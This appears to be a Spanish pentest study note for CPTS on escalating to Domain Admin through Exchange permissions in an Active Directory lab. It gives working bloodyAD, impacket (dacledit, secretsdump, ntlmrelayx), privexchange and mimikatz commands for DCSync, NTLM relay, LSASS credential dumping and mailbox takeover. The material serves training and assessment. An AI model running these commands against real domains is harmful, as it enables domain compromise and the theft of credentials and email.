---
titulo: "Exchange en AD: identificación y explotación"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Escalada de privilegios
fecha: 2026-12-04
actualizado: 2026-12-04
resumen: "Cómo Exchange recibe permisos muy amplios en AD al instalarse. Seis técnicas que permiten escalada de privilegios a Domain Admin, y su estado tras los parches: por qué funciona, explotación manual, detección y defensa."
tags: [Active Directory, Kerberos, Escalada de privilegios, DCSync, Exchange]
publicadas: 1
proximamente:
  - "Técnica 2: Organization Management"
  - "Técnica 3: servidor Exchange comprometido"
  - "Técnica 4: DACL sobre DnsAdmins"
  - "Técnica 5: Public-Information y SPN (Kerberoasting dirigido)"
  - "Técnica 6: Public-Information y altSecurityIdentities"
---

En **Active Directory**, cuando hablamos de **Exchange** (normalmente **Microsoft Exchange Server** o su versión en la nube, **Exchange Online**) es la plataforma de correo electrónico, calendario y colaboración de *Microsoft* que se apoya directamente en Active Directory para funcionar.

**Exchange** recibe permisos muy amplios en AD al instalarse, lo que proporciona a un atacante varios caminos hacia **Domain Admin** dependiendo de condiciones previas. A continuación se muestra una tabla con cada una de las técnicas, precondiciones necesarias, consecuencia de la explotación y el estado tras el parche.

| Técnica | Qué necesitas | Qué consigues | Estado tras parche |
| --- | --- | --- | --- |
| 1. EWP: WriteDacl en el dominio | Ser miembro de `Exchange Windows Permissions` (o poder añadirte) | Derechos de replicación → DCSync → compromiso total | Mitigado con las CU de feb 2019 (flag Inherit-Only). EWP sigue siendo objetivo contra usuarios no protegidos |
| 2. Organization Management | Ser miembro de `Organization Management` | Control total de la OU → te metes en EWP (técnica 1); además acceso a todos los buzones | El control de la OU es by-design; no se «parchea» |
| 3. Servidor Exchange comprometido | SYSTEM en un Exchange (ProxyShell, ProxyLogon…) | Su cuenta de equipo ya está en EWP + credenciales en LSASS | By-design. PrivExchange (relay) mitigado en 2019 |
| 4. DACL sobre DnsAdmins | Ser miembro de EWP o `Exchange Trusted Subsystem` | Te añades a `DnsAdmins` → cargas una DLL en el DC como SYSTEM | Mitigado con las CU de jun 2019 |
| 5. Public-Information → SPN | Ser miembro de `Exchange Enterprise Servers` o ETS | Escribes un SPN a una cuenta privilegiada → Kerberoasting dirigido | Mitigado con las CU de jun 2019 |
| 6. Public-Information → altSecurityIdentities | Ser miembro de `Exchange Enterprise Servers` o ETS | Mapeas un certificado a un usuario privilegiado → inicias sesión como él | Mitigado con las CU de jun 2019; además KB5014754 (enforcement en 2025) |

## Reconocimiento base

Antes de explotar nada, debemos percatarnos de si existe **Exchange**, qué versión, quién está en los grupos sensibles y quién tiene permisos abusables sobre ellos.

### Localizar los servidores Exchange

Para localizar los servidores Exchange basta con una sola query ya que el **SCP** de **Exchange** vive en la **Configuration partition**:

```bash
ldapsearch -x -H ldap://$DC_IP -D "$USR@$DOMAIN" -w $PASS \
  -b "CN=Configuration,$DOMAIN_DN" "(objectClass=msExchExchangeServer)" \
  cn serialNumber networkAddress
```

![Identificación de servidor exchange y version](./images/exchange4.png)

`serialNumber` te da la versión y el nivel de CU exactos, con eso sabremos si el entorno tiene las CU de febrero 2019 y junio 2019, es decir, qué técnicas podemos utilizar.

### Grupos de Exchange y sus miembros

Desde Linux podemos ver los grupos de **Exchange** y sus miembros:

```bash
nxc ldap $DC_IP -u $USR -p $PASS --groups | grep -i exchange
nxc ldap $DC_IP -u $USR -p $PASS --query "(memberOf=CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,$DOMAIN_DN)" ""
```

![Identificación de grupos Exchange](./images/exchange5.png)

Desde Windows:

```powershell
# ActiveDirectory
Get-ADGroupMember -Identity "Exchange Windows Permissions" -Recursive
Get-ADGroupMember -Identity "Organization Management" -Recursive
# PowerView
Get-DomainGroupMember -Identity "Exchange Trusted Subsystem" -Recurse   
```
Buscar cuentas de usuarios normales, cuentas de equipo que no sean de Exchange y grupos anidados.

### ACL clave y BloodHound

**BloodHound** es la forma más rápida de ver si los grupos de **Exchange** tienen aristas peligrosas y si alguien puede llegar a ellos.

Para ello podemos utilizar las siguientes consultas *Cypher*:

- ¿Qué tiene EWP sobre el objeto dominio? Aquí lo ideal es encontrar DCSync, WriteDacl, GenericAll

```cypher
MATCH p=(g:Group)-[r]->(d:Domain) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![EWP con WriteDacl sobre el dominio](./images/exchange1.png)

- ¿Quién puede añadir miembros o escribir la DACL de EWP?

```cypher
MATCH p=(n)-[r:AddMember|GenericAll|GenericWrite|WriteDacl|WriteOwner|Owns]->(g:Group) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![Objetos que tienen permiso para añadir miembros o escribir DACL sobre EWP](./images/exchange2.png)

- Camino desde los usuarios que controlamos hasta cualquier grupo de Exchange

```cypher
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group)) WHERE g.name CONTAINS 'EXCHANGE' RETURN p
```

## Técnica 1: EWP -> WriteDacl en el dominio -> DCSync

Al preparar Exchange 2010/2013/2016 con `setup /PrepareAD` se colocan dos ACE sobre el objeto dominio para `Exchange Windows Permissions`, y a ambas les falta el flag `INHERIT_ONLY_ACE`. El resultado es que el WriteDacl no se limita a los usuarios hijos, sino que afecta a la propia raíz del dominio, es decir cualquier miembro de EWP puede reescribir la DACL del dominio y darse a sí mismo derechos de replicación (DCSync).

### Identificación

Podemos identificar si EWP conserva WriteDacl sobre la raíz del dominio manualmente con el siguiente comando:

```powershell
$ewp = (Get-ADGroup "Exchange Windows Permissions").SID
(Get-Acl "AD:$DOMAIN_DN").Access | Where-Object { $_.IdentityReference -match 'Exchange Windows Permissions' -and $_.ActiveDirectoryRights -match 'WriteDacl' } |
  Format-List IdentityReference,ActiveDirectoryRights,ObjectType,InheritanceType,InheritanceFlags
```

Es vulnerable si aparece `WriteDacl` y `InheritanceType` sale como `None` o `All`, es decir, sin restringirse a los descendientes.

![Identificación de explotación de técnica 1 en Windows](./images/exchange6.png)

O en **BloodHound**, si existe una arista `WriteDacl` (o `DCSync`/`GenericAll`) desde `EXCHANGE WINDOWS PERMISSIONS` hacia el nodo dominio:

![Confirmación de técnica 1 debido a permiso WriteDacl sobre el dominio desde Exchange Windows Permissions](./images/exchange3.png)

### Explotación

Partimos de un usuario llamado `Pepe Botella` perteneciente al grupo **Account Operators**.

1. Añadirte al grupo **EWP**, para ello necesitas tener permisos `AddMember`/`GenericAll`, por ejemplo vía **Account Operators**.

![Account Operators tiene permisos GenericAll sobre EWP](./images/exchange7.png)

Obtenemos el **DN** (**Distinguished Name**) del grupo **Exchange Windows Permissions**.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' get object 'Exchange Windows Permissions' --attr distinguishedName
```

![Obtenemos el DN para usarlo posteriormente](./images/exchange8.png)

Añadimos el usuario `Pepe Botella` al grupo **EWP**

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos el usuario Pepe Botella al grupo EWP](./images/exchange9.png)

2. Usar el `WriteDacl` del grupo para dar al usuario `Pepe Botella` DCSync sobre el objeto dominio.

```bash
impacket-dacledit -action write -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```

![DCSync otorgado exitosamente al usuario Pepe Botella](./images/exchange10.png)

3. Realizar DCSync

```bash
impacket-secretsdump -just-dc-user INLANEFREIGHT/Administrator inlanefreight.local/'Pepe Botella':'password1234!'@172.16.5.5
```

![DCSync realizado con éxito que devuelve claves y NTLM hash de Administrator del dominio](./images/exchange11.png)

### Limpieza

1. Quitar el ACE de DCSync que nos hemos concedido

```bash
impacket-dacledit -action remove -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```
![Revocación de DCSync para el usuario Pepe Botella](./images/exchange12.png)

2. Eliminar el usuario del grupo **EWP**

```bash
bloodyAD --host 172.16.5.5 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' remove groupMember 'Exchange Windows Permissions' 'Pepe Botella'
```
![Eliminación exitosa del usuario Pepe Botella del grupo EWP](./images/exchange13.png)

### Notas del parche

Microsoft marcó esa ACE como "Inherit Only" en las CU de febrero de 2019, para que surta efecto hay que reejecutar `/PrepareAD` con la CU nueva. Aunque esté parcheado, EWP conserva WriteDacl sobre los usuarios no protegidos por AdminSDHolder, así que sigue siendo un grupo muy interesante.

## Técnica 2: Organization Management -> control de la OU -> EWP

**Organization Management** es el grupo de más rango de **Exchange**, son como los **Domain Admins** del correo. Su escalada parte de que tienen control total sobre la OU **Microsoft Exchange Security Groups**, donde está **EWP**. Cone eso tiene la capacidad de cambiar los miembros de **EWP** y enlazar con la técnica 1. Además, tiene acceso a cualquier buzón.

### Identificación

En **BloodHound** ver si existe una arista `GenericAll`/`Owns` desde `ORGANIZATION MANAGEMENT` hacia la OU o directamente hacia `EXCHANGE WINDOWS PERMISSIONS`.

![Grupo Organization Management con permisos GenericAll sobre OU](./images/exchange14.png)

También se puede utilizar el siguiente comando para ver si existe control total sobre la OU que contiene los grupos de **Exchange**:

```Powershell
$domainDN = (Get-ADDomain).DistinguishedName
$ou = "OU=Microsoft Exchange Security Groups,$domainDN"
(Get-Acl "AD:$ou").Access | Where-Object { $_.IdentityReference -match 'Organization Management' } | Format-List IdentityReference,ActiveDirectoryRights,AccessControlType
```

![Permisos que confirman el control total sobre la OU](./images/exchange15.png)

### Explotación

Partiendo de la base que tenemos el usuario `Pepe Botella` perteneciente al grupo **Account Operators** que tiene permiso `GenericAll` sobre el grupo **Organization Management**.

1. Añadimos el usuario `Pepe Botella` al grupo **Organization Management**

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Organization Management,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos exitosamente el usuario al grupo Organization Management](./images/exchange16.png)

2. Añadir la cuenta al grupo **Exchange Windows Privilege** y seguir explotación de la técnica 1.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos exitosamente el usuario al grupo EWP](./images/exchange17.png)

Aqui ya seguiriamos con la técnica 1.

#### Explotación adyacente - Acceso a buzones

Además, otra implicación que existe debido a la pertenencia al grupo **Organization Management**, es la capacidad de lectura de buzones de correo electrónico.

Desde la **Exchange Management Shell**:

```powershell
Add-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -InheritanceType All
```

Luego lo abres vía OWA o lo exportas con New-MailboxExportRequest

Si no tienes la shell pero sí credenciales de alguien con estos derechos, *MailSniper* (`Invoke-GlobalMailSearch`, `Get-GlobalAddressList`) hace lo mismo desde fuera contra OWA/EWS.

### Limpieza

```powershell
Remove-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -Confirm:$false
```

Y, si usaste la ruta a DA, deshaz la pertenencia a EWP y el ACE de DCSync como en la técnica 1.

### Notas del parche

El control de la OU es intencionado (Exchange necesita gestionar sus propios grupos), así que no hay "parche". La mitigación es el modelo de permisos dividido (AD split) y no meter administradores de sistemas en Organization Management por comodidad.

## Técnica 3: Servidor Exchange comprometido

Un **Exchange** suele escalar a **Domain Admin** de forma directa por dos motivos:

### Motivo 1 - La cuenta de equipo ya está en EWP

Si eres SYSTEM en el servidor, actúas en la red como su cuenta de equipo (`EXCH01$`), que cuelga de `Exchange Trusted Subsystem` y, a través de él, de **EWP**. Es decir, tienes la capacidad directamente a **WriteDacl** de la técnica 1 sin tocar ningún grupo. Desde SYSTEM, lanzas **DCSync** autenticado como la cuenta de equipo:

```bash
impacket-secretsdump -just-dc-user krbtgt "$DOMAIN/EXCH01\$...@$DC_IP" -hashes :<nthash>
```

#### PrivExchange (CVE-2019-0724)

Esta vulnerabilidad explotaba justamente eso sin pisar el servidor, de manera que forzaba a **Exchange** a autenticarse contra tu máquina, abusando de la API push de EWS (`pushSubscribe`), y reenviaba, mediante relay, esa autenticación NTLM a un DC por LDAP, hacindose pasar por `EXCH$` para usar su **WriteDacl** y darte **DCSync**.

```bash
impacket-ntlmrelayx -t ldap://$DC_IP --escalate-user $USR
```

```bash
python privexchange.py -ah $ATTACKER_IP $EXCH -u $USR -p $PASS -d $DOMAIN
```

Dicha vulnerabilidad está mitigada desde 2019 (por relay firmado de LDAP), pero se puede encontrar en entornos legacy.

### Motivo 2 - Credenciales en memoria

OWA/EWS/ActiveSync con auth básica o por formulario reciben la contraseña del usuario en claro y la usan para iniciar sesión en su nombre contra AD. Ese login deja las credenciales en *LSASS*. Con *SYSTEM* en el servidor:

- Con mimikatz:

```powershell
privilege::debug
sekurlsa::logonpasswords
``` 

- Con volcado LSASS y procesando offline con pypykatz:

```bash
pypykatz lsa minidump lsass.dmp
```

Con muchos usuarios entrando por OWA, más administradores por RDP al servidor, es muy probable obtener hashes NT (y contraseñas en claro si WDigest está activado)

### Obtención de SYSTEM en el Exchange

Para poder explotar esta técnica, el requisito imprescindible es obtener *SYSTEM* en el servidor **Exchange**. Si bien es cierto que no es algo común, existen vulnerabilidades del propio exchange, que en caso de no estar parcheadas, permite RCE como SYSTEM: **ProxyLogon** (CVE-2021-26855 + 27065) y **ProxyShell** (CVE-2021-34473 / 34523 / 31207).

### Limpieza

Borra webshells o artefactos que dejen ProxyLogon/ProxyShell, cualquier volcado de LSASS que subieras y las suscripciones EWS creadas. Documenta las cuentas cuyas credenciales quedaron expuestas para que el cliente las rote.